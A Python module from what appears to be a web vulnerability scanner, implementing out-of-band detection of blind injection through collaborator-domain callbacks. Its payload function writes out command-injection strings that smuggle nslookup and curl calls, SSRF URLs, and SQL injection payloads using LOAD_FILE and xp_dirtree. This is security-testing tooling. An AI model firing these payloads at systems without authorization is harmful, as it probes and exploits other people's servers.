"""
    Out-of-band (OOB) detection.

    Some injection is blind: the response never changes, but the server can be
    made to reach out to a host you control (a DNS lookup or an HTTP request).
    This module mints a unique subdomain per injection point under a collaborator
    domain (`--oob-host`, e.g. an interactsh or Burp Collaborator domain), fires
    payloads that make a vulnerable target call home, and then correlates which
    tokens were seen.

    Correlation is pluggable. With `--oob-poll URL` (a collaborator that returns
    the subdomains/tokens it has seen as JSON) hits are confirmed automatically;
    without it the token->injection-point map is written to the report so the
    operator can check their collaborator by hand.
"""
from __future__ import annotations

import logging
import time
from collections.abc import Mapping
from typing import TYPE_CHECKING, Any
from uuid import uuid4

import requests

from ..core.reporting import Finding
from ..runtime import runstate
from ..runtime.throttle import SEND_ERRORS

if TYPE_CHECKING:
    from ..fuzzers.active_checks import InjectionPoint

log = logging.getLogger(__name__)


def mint_token(prefix: str = "fz") -> str:
    """A short, unique, DNS-safe correlation token."""
    return prefix + uuid4().hex[:12]


CLASSES = ("cmdi", "ssrf", "sqli")


def oob_payloads(fqdn: str, classes: list[str] | None = None) -> list[tuple[str, str]]:
    """
        Payloads that make a vulnerable target reach out to `fqdn`, grouped by
        class. Returns [(class, payload), ...].
    """
    want = set(classes or CLASSES)
    out = []

    if "cmdi" in want:
        # Blind OS command injection: force a DNS lookup / HTTP callout.
        for sep in (";", "|", "&&", "\n"):
            out.append(("cmdi", "%s nslookup %s" % (sep, fqdn)))
            out.append(("cmdi", "%s curl http://%s/" % (sep, fqdn)))
        out.append(("cmdi", "$(nslookup %s)" % fqdn))
        out.append(("cmdi", "`nslookup %s`" % fqdn))

    if "ssrf" in want:
        # The value itself is a URL the server may fetch.
        out.append(("ssrf", "http://%s/" % fqdn))
        out.append(("ssrf", "https://%s/" % fqdn))
        out.append(("ssrf", "//%s/" % fqdn))

    if "sqli" in want:
        # Classic OOB SQLi: UNC path / LOAD_FILE make the DB resolve the host.
        out.append(("sqli", "' UNION SELECT LOAD_FILE(CONCAT('\\\\\\\\%s\\\\a'))-- -" % fqdn))
        out.append(("sqli", "'; EXEC master..xp_dirtree '\\\\%s\\a'-- -" % fqdn))
        out.append(("sqli", "' AND LOAD_FILE(CONCAT('\\\\\\\\%s\\\\a'))-- -" % fqdn))

    return out


class NullOOBClient:
    """No collaborator poll endpoint: nothing is ever auto-confirmed."""
    wait_seconds = 0.0          # never waited for: it is asked once

    def poll(self) -> set[Any]:
        return set()


class HTTPOOBClient:
    """
        Poll a collaborator endpoint that returns the tokens/subdomains it has
        seen as JSON (a list, or an object with a 'tokens'/'results' list, or any
        JSON we can scan for known tokens). Works with a simple self-hosted
        interactsh-style sink; it does not speak interactsh's encrypted protocol.
    """
    polls = 3           # a callback can arrive a moment after the request
    wait_seconds = 2.0

    def __init__(self, url: str, session: requests.Session, timeout: float = 10) -> None:
        self.url = url
        self.session = session
        self.timeout = timeout

    def poll(self) -> str | None:
        """The collaborator's answer, or None when it could not be read."""
        try:
            resp = self.session.get(self.url, timeout=self.timeout)
        except SEND_ERRORS:
            log.debug("OOB poll failed for %s", self.url, exc_info=True)
            return None
        if resp.status_code >= 400:
            log.debug("OOB poll of %s answered %s", self.url, resp.status_code)
            return None
        text = resp.text or ""
        # Return the raw text; correlation scans it for each known token so we do
        # not depend on one collaborator's exact JSON shape.
        return text


def _seen(poll_result: Any, token: str) -> bool:
    """Names have no case, and some resolvers mix it on purpose (0x20 encoding)."""
    if isinstance(poll_result, (set, list, tuple)):
        return any(token.lower() in str(x).lower() for x in poll_result)
    return token.lower() in str(poll_result or "").lower()


def run_oob(points: list[InjectionPoint], host: str, client: NullOOBClient | HTTPOOBClient | None = None,
            classes: list[str] | None = None) -> tuple[list[Finding], list[dict[str, Any]]]:
    """
        Fire OOB payloads at every injection point, record token->point, then
        ask the client which tokens were seen.

        Returns (findings, correlation) where correlation is a list of dicts
        {token, fqdn, url, method, param, class, payload} for the report, and findings holds a
        confirmed Finding per token the collaborator saw.
    """
    client = client or NullOOBClient()
    host = host.strip().lstrip(".")
    correlation = []

    # Build and send: one token per (point, class, payload) so a hit pinpoints
    # exactly which injection fired.
    token_map = {}
    for point in points:
        for cls, template in oob_payloads("{FQDN}", classes):
            token = mint_token()
            fqdn = "%s.%s" % (token, host)
            payload = template.replace("{FQDN}", fqdn)
            token_map[token] = {"token": token, "fqdn": fqdn, "url": point.url,
                                "method": point.method, "param": point.param,
                                "class": cls, "payload": payload}
            try:
                point.send(payload)
            except SEND_ERRORS:
                log.debug("OOB send failed on %s", point.param, exc_info=True)
            correlation.append(token_map[token])

    result = _poll(client, token_map)
    findings = []
    for token, rec in token_map.items():
        if _seen(result, token):
            f = Finding(
                type="oob",
                url=rec["url"],
                method=rec["method"] or "",
                param=rec["param"],
                payload=rec["payload"],
                indicator="oob_callback (%s)" % rec["class"],
                status_code=None,
                count=1,
                payload_samples=[rec["payload"]],
                response_snippet="callback to %s" % rec["fqdn"],
                confidence="confirmed",
            )
            f.evidence = {"oob_host": host, "fqdn": rec["fqdn"], "token": token,
                          "class": rec["class"]}
            f.bail = True
            findings.append(f)

    return findings, correlation


def _poll(client: NullOOBClient | HTTPOOBClient, tokens: Mapping[str, dict[str, Any]]) -> list[str]:
    """
        Everything the collaborator reports, asked a few times since a callback
        can be late. If no poll could be read, the run is not a clean one.
    """
    answers = []
    polls = max(1, getattr(client, "polls", 1)) if tokens else 0
    for i in range(polls):
        if i:
            time.sleep(client.wait_seconds)
        answer = client.poll()
        if answer is not None:
            answers.append(str(answer))
        if all(_seen(answers, token) for token in tokens):
            break
    if polls and not answers:
        runstate.problem("the OOB collaborator (--oob-poll) could not be read, so callbacks were not checked")
    return answers
